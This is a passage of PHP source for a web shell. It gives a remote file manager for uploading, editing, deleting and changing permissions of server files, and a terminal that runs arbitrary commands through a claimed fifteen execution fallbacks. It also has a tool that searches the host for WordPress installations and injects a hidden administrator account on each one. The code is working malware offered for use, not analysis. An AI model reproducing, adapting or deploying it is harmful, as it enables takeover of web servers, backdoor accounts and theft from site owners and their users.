                echo "\n✅ Credentials: $new_u : $new_p\n";
                echo "🔑 Login with these credentials on any injected site.\n";
            }
        }
        
        $result_output = ob_get_clean();
    }
    
    _head('Add Admin');
    echo '<div class="top"><span class="brand"><i>&#9670;</i>ADD ADMIN</span><div class="top-r">';
    echo '<a href="?home=1" class="pill pill-home">🏠 Home</a>';
    echo '<a href="'.L($d).'" class="pill">Files</a>';
    echo '<a href="?info=1" class="pill pill-cyan">📊 Info</a>';
    if($HASH!=='')echo '<a href="?logout=1" class="pill pill-red">Logout</a>';
    echo '</div></div><div class="wrap">';
    
    echo '<div class="admin-box">';
    echo '<div class="title">👑 Add WordPress Admin</div>';
    echo '<div class="sub">Automatically finds all WordPress sites and injects an admin user.</div>';
    echo '<form method="POST">';
    echo '<input type="hidden" name="action" value="add_admin">';
    echo '<div class="field"><label>🔍 Search Path</label><input type="text" name="path" value="' . h(getcwd()) . '" placeholder="/home/user/public_html"></div>';
    echo '<div class="field"><label>👤 Username</label><input type="text" name="username" value="admin_secure"></div>';
    echo '<div class="field"><label>🔑 Password</label><input type="text" name="password" value="lol@2026"></div>';
    echo '<div class="field"><label>📧 Email</label><input type="text" name="email" value="admin@admin.com"></div>';
    echo '<button type="submit" class="btn accent" style="padding:10px 30px;margin-top:5px;">🚀 Add Admin</button>';
    echo '</form>';
    if ($result_output) {
        echo '<div class="output">' . h($result_output) . '</div>';
    }
    echo '</div>';
    
    echo '</div>';
    _foot();exit;
}

// ============================================================
// DOWNLOAD, UPLOAD, DELETE, MKDIR, RENAME, CHMOD, SAVE
// ============================================================

// ============================================================
// DOWNLOAD
// ============================================================
if(isset($_GET['dl'])&&is_file($d.'/'.$_GET['dl'])){
    $f=$d.'/'.$_GET['dl'];header('Content-Type:application/octet-stream');
    header('Content-Disposition:attachment;filename="'.basename($f).'"');header('Content-Length:'.filesize($f));
    $h=fopen($f,'rb');fpassthru($h);fclose($h);exit;
}

// ============================================================
// UPLOAD
// ============================================================
if(isset($_FILES['f'])&&$_FILES['f']['error'][0]==0){
    $c=0;
    for($i=0;$i<count($_FILES['f']['name']);$i++){
        if($_FILES['f']['error'][$i]==0){
            $dest = $d.'/'.basename($_FILES['f']['name'][$i]);
            if(move_uploaded_file($_FILES['f']['tmp_name'][$i], $dest)){
                $c++;
            }
        }
    }
    if($c>0){
        $msg = "✅ Uploaded $c file(s)";
        $msg_type = 'success';
    } else {
        $msg = "❌ Upload failed";
        $msg_type = 'error';
    }
}

// ============================================================
// DELETE
// ============================================================
if(isset($_GET['rm'])){
    $t = $d.'/'.basename($_GET['rm']);
    if(_del($t)){
        $redirect_url = '?d=' . urlencode($d);
        if(isset($_GET['tab'])) $redirect_url .= '&tab=' . $_GET['tab'];
        header('Location: ' . $redirect_url);
        exit;
    } else {
        $msg = "❌ Delete failed";
        $msg_type = 'error';
    }
}

// ============================================================
// MKDIR
// ============================================================
if(isset($_POST['mk'])&&$_POST['mk']!=''){
    $p = $d.'/'.basename($_POST['mk']);
    if(!file_exists($p)){
        if(isset($_POST['t']) && $_POST['t']=='d'){
            if(@mkdir($p, 0755, true)){
                $msg = "✅ Created folder: " . $_POST['mk'];
                $msg_type = 'success';
            } else {
                $msg = "❌ Failed to create folder";
                $msg_type = 'error';
            }
        } else {
            if(_write($p, '')){
                $msg = "✅ Created file: " . $_POST['mk'];
                $msg_type = 'success';
            } else {
                $msg = "❌ Failed to create file";
                $msg_type = 'error';
            }
        }
    } else {
        $msg = "⚠️ Already exists";
        $msg_type = 'error';
    }
}

// ============================================================
// RENAME
// ============================================================
if(isset($_POST['ro'])&&isset($_POST['rn'])&&$_POST['rn']!=''){
    $o = $d.'/'.basename($_POST['ro']);
    $n = $d.'/'.basename($_POST['rn']);
    if($o !== $n){
        if(@rename($o, $n)){
            $msg = "✅ Renamed: " . $_POST['ro'] . " → " . $_POST['rn'];
            $msg_type = 'success';
        } elseif(@copy($o, $n)){
            @unlink($o);
            $msg = "✅ Renamed (copy method): " . $_POST['ro'] . " → " . $_POST['rn'];
            $msg_type = 'success';
        } else {
            $msg = "❌ Rename failed";
            $msg_type = 'error';
        }
    } else {
        $msg = "⚠️ Same name";
        $msg_type = 'error';
    }
}

// ============================================================
// SAVE FILE
// ============================================================
if(isset($_POST['sf'])&&isset($_POST['sc'])){
    if(_write($_POST['sf'], $_POST['sc'])){
        $msg = "✅ Saved: " . basename($_POST['sf']);
        $msg_type = 'success';
    } else {
        $msg = "❌ Save failed";
        $msg_type = 'error';
    }
}

// ============================================================
// CHMOD
// ============================================================
if(isset($_POST['ch_path'])&&isset($_POST['ch_val'])){
    $cp = $d.'/'.basename($_POST['ch_path']);
    if(@chmod($cp, octdec($_POST['ch_val']))){
        $msg = "✅ Chmod " . basename($cp) . " → " . $_POST['ch_val'];
        $msg_type = 'success';
    } else {
        $msg = "❌ Chmod failed";
        $msg_type = 'error';
    }
}

if(isset($_GET['home'])){
    header('Location: ?d='.rawurlencode($SHELL_HOME));
    exit;
}

// ============================================================
// TERMINAL - WITH 15 METHODS
// ============================================================
if(isset($_GET['term'])){
    $out='';$raw_cmd='';
    if(isset($_POST['ucmd'])&&$_POST['ucmd']!=''){
        $raw_cmd=base64_decode($_POST['ucmd']);if($raw_cmd===false)$raw_cmd='';
        if($raw_cmd!==''){
            if(preg_match('/^cd\s+(.+)$/',$raw_cmd,$m)){
                $nd=trim($m[1]);
                if($nd[0]!=='/'&&!(strlen($nd)>1&&$nd[1]===':'))$nd=$d.'/'.$nd;
                $nd=str_replace('\\','/',$nd);$resolved=realpath($nd);
                if($resolved&&is_dir($resolved)){header('Location:?d='.rawurlencode(str_replace('\\','/',$resolved)).'&term=1');exit;}
                else $out='cd: no such directory: '.$nd;
            }else{
                $out=_esek('cd '._esa($d).' && '.$raw_cmd,true);
            }
        }
    }
    _head('Terminal');
    echo '<div class="top"><span class="brand"><i>&#9670;</i>TERMINAL</span><div class="top-r">';
    echo '<a href="?home=1" class="pill pill-home">🏠 Home</a>';
    echo '<a href="'.L($d).'" class="pill">Files</a>';
    echo '<a href="?info=1" class="pill pill-cyan">📊 Info</a>';
    echo '<a href="?admin=1" class="pill pill-admin">👑 Admin</a>';
    if($HASH!=='')echo '<a href="?logout=1" class="pill pill-red">Logout</a>';
    echo '</div></div><div class="wrap">';
    echo '<div class="path"><span style="color:var(--text3)">cwd</span><span class="sep">&rarr;</span><span style="color:var(--cyan)">'.h($d).'</span>';
    echo ' <a href="?home=1" class="home-link">🏠</a></div>';
    if($raw_cmd!==''||$out!==''){
        echo '<div class="t-bar"><div class="t-dots"><i class="r"></i><i class="y"></i><i class="g"></i></div><span class="t-lbl">output (15 methods)</span></div>';
        echo '<div class="t-out">';
        if($raw_cmd!=='')echo '<span class="ps">$ </span><span class="cm">'.h($raw_cmd).'</span>'."\n";
        if($out!==''){
            if(strpos($out,'[All disabled]')!==false || strpos($out,'All 15 execution methods failed')!==false){
                echo '<span class="er">⚠️ ' . h($out) . '</span>';
            } else {
                echo '<span class="op">'.h($out).'</span>';
            }
        }
        echo '</div>';
    }
    echo '<form method=post id=tf class="t-form"><span class="t-p">$</span><input type=text id=ci class="t-i" placeholder="command..." autofocus><input type=hidden name=ucmd id=uc><button type=submit class="btn accent sm">Run</button></form>';
    echo '<div style="margin-top:8px;font-size:11px;color:var(--text3);font-family:var(--mono);">⚡ 15 execution methods: exec, passthru, system, shell_exec, popen, proc_open, pcntl_exec, curl, expect, FFI, COM, eval, temp, file_get, include</div>';
    echo '<script>document.getElementById("tf").onsubmit=function(){document.getElementById("uc").value=btoa(document.getElementById("ci").value);return true;};</script>';
    echo '</div>';_foot();exit;
}

// ============================================================
// CHMOD
// ============================================================
if(isset($_GET['chmod'])){
    $cf=$_GET['chmod'];$fp=$d.'/'.basename($cf);$cur=perm($fp);
    _head('Chmod');
    echo '<div class="wrap"><div class="modal"><div class="card">';
    echo '<h3 style="color:var(--cyan);font-size:15px;margin-bottom:4px">Chmod</h3>';
    echo '<p style="color:var(--text3);font-size:12px;font-family:var(--mono);margin-bottom:14px">'.h($cf).'</p>';
    echo '<form method=post action="'.L($d).'" id=chf>';
    echo '<input type=hidden name=ch_path value="'.h($cf).'">';
    echo '<div class="chmod-preview" id="cv">'.$cur.'</div>';
    echo '<input type=text name=ch_val id="chv" value="'.$cur.'" class="inp full" style="text-align:center;font-family:var(--mono);font-size:16px;font-weight:700;margin-bottom:10px">';
    echo '<div class="chmod-grid">';
    $labels=array('Owner','Group','Public');
    $perms=array('r','w','x');
    $oct=octdec($cur);
    for($g=0;$g<3;$g++){
        echo '<div class="chmod-col"><label>'.$labels[$g].'</label><div class="chmod-cb">';
        for($p=0;$p<3;$p++){
            $bit=1<<(8-($g*3+$p));
            $checked=($oct&$bit)?'checked':'';
            echo '<label><input type=checkbox class="cb" data-bit="'.$bit.'" '.$checked.'>'.$perms[$p].'</label>';
        }
        echo '</div></div>';
    }
    echo '</div>';
    echo '<div style="display:flex;gap:8px;margin-top:14px;flex-wrap:wrap"><button type=submit class="btn accent" style="flex:1">Apply</button><a href="'.L($d).'" class="btn" style="flex:1;text-align:center">Cancel</a></div>';
    echo '</form>';
    echo '<script>
var cbs=document.querySelectorAll(".cb"),inp=document.getElementById("chv"),pv=document.getElementById("cv");
function upd(){var v=0;for(var i=0;i<cbs.length;i++){if(cbs[i].checked)v+=parseInt(cbs[i].getAttribute("data-bit"));}var s="0"+v.toString(8);inp.value=s;pv.textContent=s;}
for(var i=0;i<cbs.length;i++)cbs[i].onchange=upd;
inp.oninput=function(){var o=parseInt(this.value,8);if(!isNaN(o)){for(var i=0;i<cbs.length;i++){var b=parseInt(cbs[i].getAttribute("data-bit"));cbs[i].checked=(o&b)?true:false;}pv.textContent=this.value;}};
</script>';
    echo '</div></div></div>';_foot();exit;
}

// ============================================================
// RENAME
// ============================================================
if(isset($_GET['ren'])){
    $rf=$_GET['ren'];_head('Rename');
    echo '<div class="wrap"><div class="modal"><div class="card">';
    echo '<h3 style="color:var(--cyan);font-size:15px;margin-bottom:4px">Rename</h3>';
    echo '<p style="color:var(--text3);font-size:12px;font-family:var(--mono);margin-bottom:14px">'.h($rf).'</p>';
    echo '<form method=post action="'.L($d).'"><input type=hidden name=ro value="'.h($rf).'"><input type=text name=rn value="'.h($rf).'" class="inp full" style="padding:10px" autofocus>';
    echo '<div style="display:flex;gap:8px;margin-top:12px;flex-wrap:wrap"><button type=submit class="btn accent" style="flex:1">Rename</button><a href="'.L($d).'" class="btn" style="flex:1;text-align:center">Cancel</a></div></form>';
    echo '</div></div></div>';_foot();exit;
}

// ============================================================
// EDITOR - ALL FILE TYPES
// ============================================================
if(isset($_GET['ed']) && !empty($_GET['ed'])){
    $ef = $d.'/'.basename($_GET['ed']);
    $content = '';
    $is_binary = false;
    
    if(is_file($ef) && is_readable($ef)){
        $content = _read($ef);
        if($content !== false && strlen($content) > 0){
            $binary_check = substr($content, 0, 1024);
            if(preg_match('/[\x00-\x08\x0B\x0C\x0E-\x1F]/', $binary_check)){
                $is_binary = true;
            }
        }
    }
    
    _head('Edit: ' . basename($ef));
    echo '<div class="top"><span class="brand"><i>&#9670;</i>EDITOR</span><div class="top-r">';
    echo '<span style="color:var(--text3);font-family:var(--mono);font-size:12px">' . h(basename($ef)) . '</span>';
    echo '<a href="?home=1" class="pill pill-home">🏠 Home</a>';
    echo '<a href="' . L($d) . '" class="pill">Back</a>';
    echo '<a href="' . L($d) . '&view=' . rawurlencode(basename($ef)) . '" class="pill pill-cyan">👁️ View</a>';
    echo '</div></div>';
    echo '<div class="wrap">';
    if($msg)echo '<div class="msg msg-ok">'.h($msg).'</div>';
    
    if($is_binary){
        echo '<div class="msg msg-ok">🔍 Binary file - showing hex. Use download to save.</div>';
        $hex = chunk_split(bin2hex($content), 2, ' ');
        echo '<textarea class="ed" style="min-height:400px;font-size:11px;" readonly>' . h($hex) . '</textarea>';
        echo '<div style="margin-top:10px;display:flex;gap:8px;flex-wrap:wrap;">';
        echo '<a href="' . L($d) . '&dl=' . rawurlencode(basename($ef)) . '" class="btn accent">⬇️ Download</a>';
        echo '<a href="' . L($d) . '" class="btn">📁 Back</a>';
        echo '</div>';
    } else {
        echo '<form method=post>';
        echo '<textarea name="sc" class="ed">' . h($content) . '</textarea>';
        echo '<input type="hidden" name="sf" value="' . h($ef) . '">';
        echo '<div style="margin-top:10px;display:flex;gap:8px;flex-wrap:wrap;">';
        echo '<button type="submit" class="btn accent">💾 Save</button>';
        echo '<a href="' . L($d) . '" class="btn">📁 Cancel</a>';
        echo '<a href="' . L($d) . '&dl=' . rawurlencode(basename($ef)) . '" class="btn">⬇️ Download</a>';
        echo '</div>';
        echo '</form>';
    }
    echo '</div>';
    _foot();
    exit;
}

// ============================================================
// FILES - MAIN
// ============================================================
_head('Files');
echo '<div class="top"><span class="brand"><i>&#9670;</i>'.$TITLE.'</span><div class="top-r">';
echo '<a href="?home=1" class="pill pill-home">🏠 Home</a>';
echo '<a href="'.L($d).'&term=1" class="pill pill-cyan">Terminal</a>';
echo '<a href="?info=1" class="pill pill-cyan">📊 Info</a>';
echo '<a href="?admin=1" class="pill pill-admin">👑 Admin</a>';
if($HASH!=='')echo '<a href="?logout=1" class="pill pill-red">Logout</a>';
echo '</div></div><div class="wrap">';

// Breadcrumb
echo '<div class="path">';
echo '<a href="?home=1" class="home-link">🏠</a> <span class="sep">|</span> ';
$parts=explode('/',$d);$acc='';
foreach($parts as $k=>$p){
    if($k==0){if($p===''){echo '<a href="'.L('/').'">/</a>';$acc='';}else{$acc=$p;echo '<a href="'.L($acc.'/').'">'.$p.'</a><span class="sep">/</span>';}continue;}
    if($p==='')continue;$acc.='/'.$p;
    if($k==count($parts)-1)echo '<span style="color:var(--cyan);font-weight:600">'.$p.'</span>';
    else echo '<a href="'.L($acc).'">'.$p.'</a><span class="sep">/</span>';
}
echo '</div>';

// Show message
if($msg){
    $tc = (strpos($msg,'❌')!==false || strpos($msg,'⚠️')!==false || strpos($msg,'Failed')!==false) ? 'msg-err' : 'msg-ok';
    echo '<div class="msg '.$tc.'">'.h($msg).'</div>';
}

echo '<div class="toolbar">';
echo '<form method=post><input name=mk placeholder="folder name" class="inp" size=14><input type=hidden name=t value=d><button type=submit class="btn sm">+Folder</button></form>';
echo '<form method=post><input name=mk placeholder="file name" class="inp" size=14><input type=hidden name=t value=f><button type=submit class="btn sm">+File</button></form>';
echo '<form method=post enctype="multipart/form-data"><input type=file name="f[]" multiple class="inp" style="padding:4px"><button type=submit class="btn accent sm">Upload</button></form>';
echo '</div>';

echo '<table class="tbl"><tr><th>Name</th><th>Size</th><th>Perm</th><th>Modified</th><th>Actions</th></tr>';
if(dirname($d)!==$d)echo '<tr><td colspan=5 class="nm"><a href="'.L(dirname($d)).'">&#8617; ..</a></td></tr>';
$all=_scan($d);
if(!$all){echo '<tr><td colspan=5 style="color:var(--text3)">Cannot read</td></tr></table></div>';_foot();exit;}
$ds=$fs=array();
foreach($all as $i){if($i=='.'||$i=='..')continue;if(is_dir($d.'/'.$i))$ds[]=$i;else $fs[]=$i;}
sort($ds);sort($fs);

foreach($ds as $i){
    $fp=$d.'/'.$i;$m=date('Y-m-d H:i',@filemtime($fp));$pm=perm($fp);
    $pw=@is_writable($fp);$pr=@is_readable($fp);
    $pc=$pw?'color:var(--green2)':($pr?'color:var(--amber)':'color:var(--red2)');
    echo '<tr><td class="nm"><span class="ic">&#128193;</span><a href="'.L($fp).'"><b>'.h($i).'</b></a></td>';
    echo '<td class="mt">&mdash;</td><td class="mt" style="'.$pc.'">'.$pm.'</td><td class="mt">'.$m.'</td>';
    echo '<td class="act"><a href="'.L($d).'&ren='.rawurlencode($i).'">ren</a><a href="'.L($d).'&chmod='.rawurlencode($i).'">chmod</a><a href="'.L($d).'&rm='.rawurlencode($i).'" onclick="return confirm(\'Delete '.addslashes($i).'?\')" class="x">del</a></td></tr>';
}
foreach($fs as $i){
    $fp=$d.'/'.$i;$m=date('Y-m-d H:i',@filemtime($fp));$s=sz(@filesize($fp));$pm=perm($fp);
    $pw=@is_writable($fp);$pr=@is_readable($fp);
    $pc=$pw?'color:var(--green2)':($pr?'color:var(--amber)':'color:var(--red2)');
    $ext=strtolower(pathinfo($i,PATHINFO_EXTENSION));
    $ic='&#128196;';
    if(in_array($ext,array('jpg','jpeg','png','gif','webp','svg','ico','bmp')))$ic='&#128248;';
    elseif(in_array($ext,array('php','js','py','sh','rb','pl','ts','go','rs')))$ic='&#128187;';
    elseif(in_array($ext,array('zip','rar','tar','gz','7z','bz2')))$ic='&#128230;';
    elseif(in_array($ext,array('mp4','mp3','avi','mkv','wav','flac','ogg')))$ic='&#127925;';
    elseif(in_array($ext,array('pdf','doc','docx','xls','xlsx','ppt')))$ic='&#128209;';
    echo '<tr><td class="nm"><span class="ic">'.$ic.'</span>'.h($i).'</td>';
    echo '<td class="mt">'.$s.'</td><td class="mt" style="'.$pc.'">'.$pm.'</td><td class="mt">'.$m.'</td>';
    echo '<td class="act">';
    echo '<a href="'.L($d).'&view='.rawurlencode($i).'" class="v" title="View">👁️</a>';
    echo '<a href="'.L($d).'&dl='.rawurlencode($i).'" title="Download">⬇️</a>';
    echo '<a href="'.L($d).'&ed='.rawurlencode($i).'" title="Edit ALL file types">✏️</a>';
    echo '<a href="'.L($d).'&ren='.rawurlencode($i).'" title="Rename">ren</a>';
    echo '<a href="'.L($d).'&chmod='.rawurlencode($i).'" title="Chmod">chmod</a>';
    echo '<a href="'.L($d).'&rm='.rawurlencode($i).'" onclick="return confirm(\'Delete '.addslashes($i).'?\')" class="x" title="Delete">del</a>';
    echo '</td></tr>';
}
echo '</table>';
echo '<div class="cnt">'.count($ds).' dirs &middot; '.count($fs).' files &middot; 15 execution methods</div>';
echo '</div>';
_foot();
?>
